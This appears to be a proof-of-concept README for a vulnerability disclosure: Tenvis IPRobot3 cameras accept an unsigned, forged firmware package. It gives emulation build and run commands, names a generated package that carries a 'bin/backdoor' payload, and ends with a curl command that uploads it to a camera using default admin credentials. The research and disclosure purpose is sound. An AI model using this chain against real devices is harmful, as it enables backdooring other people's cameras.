# B10-05 PoC — Tenvis IPRobot3 `1.2.1.2.pkg`: unsigned update package accepted and unpacked by the unmodified vendor chain

Everything here runs on an analysis host (tested: qemu-user 10.2.1, clang 21 + lld, bwrap, dpkg-deb, curl,
python3). No device is contacted. Run the steps from a scratch copy of this directory, because step 3
downloads ~4 MB of Debian packages and step 4 builds a jail (about 25 MB) next to the scripts.

## Layout

| File | Purpose |
|---|---|
| `extract_pkg.py` | walks the EOCD-less, truncated zip of the `.pkg` into `<out>/mnt/mtd/…` (200 valid members) |
| `unzip_inner.py` | extracts the ELF stored in the zip-wrapped `mnt/mtd/ipc/ipc_server` |
| `emu/make_pkg.py` | builds `evil_V1.2.1.0.0.pkg` (zip with `mnt/mtd/ipc/run`, `bin/backdoor` + 128-byte trailer) and the multipart body |
| `emu/driver.c` | ARM shared object loaded with `LD_PRELOAD` into the vendor `ipc_server`: fills the HTTP connection descriptor (method, URL, headers, client socket, privilege level) and calls the vendor CGI entry `0x115e0` |
| `emu/wrap.c` | x86-64 static helper: userland entry points (`/bin/sh`, `/bin/unzip`, …) re-enter qemu with the armel busybox applet named by `argv[0]` (stands in for binfmt) |
| `emu/getpkgs.sh` | fetches Debian 12 armel glibc/libgcc/libssl1.0.0 and busybox-static into `emu/runtime/` |
| `emu/build.sh` | builds `drv.so`/`wrap` and the bwrap jail `emu/jail1/` (shipped application partition + vendor ELFs + driver) |
| `emu/run_poc.sh <mode>` | resets the jail and runs the chain; `0` = attack, `1`–`3` = controls |
| `evidence/` | real output of the four runs and the annotated disassembly used for the screenshots |

## Reproduce

```sh
# 1-2: unpack (read-only on the firmware)
python3 -I poc/extract_pkg.py <1.2.1.2.pkg> poc/_unpack/rootfs
python3 -I poc/unzip_inner.py poc/_unpack/rootfs/mnt/mtd/ipc/ipc_server poc/_unpack/ipc_server
# 3-4: runtime pieces + jail
cd poc/emu && bash getpkgs.sh && bash build.sh
# 5: attack and controls
bash run_poc.sh 0      # admin session (privilege 15) + forged package
bash run_poc.sh 1      # privilege 3          -> "upload: access forbidden!"
bash run_poc.sh 2      # wrong trailer flag   -> "upload: verify flag(0x46567869) error!"
bash run_poc.sh 3      # wrong trailer type   -> "upload: verify type(4098 : 4097) error!"
```

`run_poc.sh` prints the full console and then a summary of the files in the emulated root that differ from
the shipped state (`run/m<mode>/stage.log`, `run/m<mode>/after.txt`). Mode 0 takes about 35 s (the vendor
updater sleeps 10 s + 8 s).

## What is and is not vendor code

* Unmodified: `ipc_server` (sha256 `60ecea29…`), the updater ELF (sha256 `e8c559cf…`, stored as
  `upgrade.real`), every script and config of the shipped application partition.
* Substituted by the lab: the HTTP front-end (the driver calls the CGI entry directly), two words of the
  boot-time config-table entry 6, Debian armel glibc 2.36 / busybox 1.35 for the device toolbox, the binfmt
  stand-in (`wrap`, and a 2-line `/mnt/mtd/ipc/upgrade` that re-enters qemu for `upgrade.real`).
* Device-side request that corresponds to the emulated call (not sent by this PoC):

```sh
curl -u admin:admin -F "setting_file=@evil_V1.2.1.0.0.pkg" \
     "http://<camera>/cgi-bin/hi3510/upgrade.cgi?-filename=evil_V1.2.1.0.0.pkg"
```
